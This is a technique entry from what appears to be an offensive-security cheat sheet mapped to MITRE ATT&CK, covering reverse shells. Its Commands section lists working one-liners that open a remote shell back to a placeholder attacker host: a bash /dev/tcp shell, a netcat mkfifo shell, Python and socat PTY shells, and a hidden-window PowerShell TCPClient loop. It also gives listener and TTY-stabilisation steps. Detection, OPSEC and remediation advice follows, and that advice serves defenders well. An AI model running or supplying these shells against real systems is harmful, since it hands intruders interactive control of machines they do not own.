---
id: EXE-REVERSE-SHELL
title: "Reverse Shells (bash / python / powershell / nc / socat)"
category: execution
attack: ["T1059", "T1059.004", "T1059.001", "T1059.006", "T1095"]
platforms: ["linux", "windows", "macos"]
tags: ["reverse-shell", "netcat", "bash", "python", "powershell"]
tools: ["nc", "bash", "python", "powershell", "socat"]
risk: medium
---
# Reverse Shells (bash / python / powershell / nc / socat)

> **ATT&CK:** T1059, T1059.004, T1059.001, T1059.006, T1095 · **Category:** Execution · **Platforms:** linux, windows, macos · **OPSEC risk:** medium

## Overview

A reverse shell makes the target connect outbound to an attacker-controlled listener and pipes a command interpreter over that socket. It is the most common post-exploitation foothold because outbound connections usually survive inbound firewalls and NAT. You reach for it immediately after landing code execution (web RCE, deserialization, command injection) to get an interactive session.

## Commands

```bash
# Attacker listener. Use `rlwrap nc -lvnp <LPORT>` for history/arrow keys.
nc -lvnp <LPORT>
# Classic Bash /dev/tcp reverse shell; no extra binaries needed on Linux.
bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1
# Netcat reverse shell for builds of nc compiled without the -e flag.
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <LHOST> <LPORT> > /tmp/f
# Python reverse shell that spawns a PTY for a semi-interactive session.
python3 -c 'import socket,subprocess,os,pty;s=socket.socket();s.connect(("<LHOST>",<LPORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'
# Socat gives a fully interactive TTY; pair with `socat file:`tty`,raw,echo=0 TCP-LISTEN:<LPORT>` on the attacker side.
socat TCP:<LHOST>:<LPORT> EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane
# PowerShell one-liner reverse shell for Windows targets.
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<LHOST>',<LPORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}"
# TTY upgrade sequence to stabilise a dumb nc shell (tab-complete, job control).
python3 -c 'import pty;pty.spawn("/bin/bash")'; then Ctrl-Z; stty raw -echo; fg; export TERM=xterm
```

## Detection & OPSEC

High-signal activity. On Linux, auditd execve records interpreter processes with a network context, and a web/app service account spawning bash/sh/python is a strong parent-child anomaly; EDR flags processes that hold a socket mapped to stdin/stdout. On Windows, Sysmon Event ID 1 captures powershell.exe with -nop/-w hidden and TCPClient usage, EID 3 logs the outbound connection, and Script Block Logging (4104) exposes the socket loop. Network-side: outbound to an unusual high port, long-lived low-volume sessions, and egress to a non-business IP all show up in NetFlow/Zeek. Raw TCP shells (nc/socat) have no TLS, so a proxy or IDS sees cleartext command output.

## Remediation

Egress filtering with default-deny outbound and an allowlist of required destinations/ports kills most reverse shells. Enforce application allowlisting (WDAC/AppLocker on Windows; restrict interpreters for service accounts on Linux). Enable and ship PowerShell Script Block Logging (4104), Module Logging (4103), and transcription; set Constrained Language Mode and remove PowerShell v2. Alert on parent-child anomalies (httpd/nginx/java spawning a shell), on interpreters holding network sockets, and on `/dev/tcp` usage. Deploy EDR with behavioural detections for shell-over-socket patterns.

## References

- https://attack.mitre.org/techniques/T1059/
- https://book.hacktricks.xyz/generic-methodologies-and-resources/reverse-shells
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md

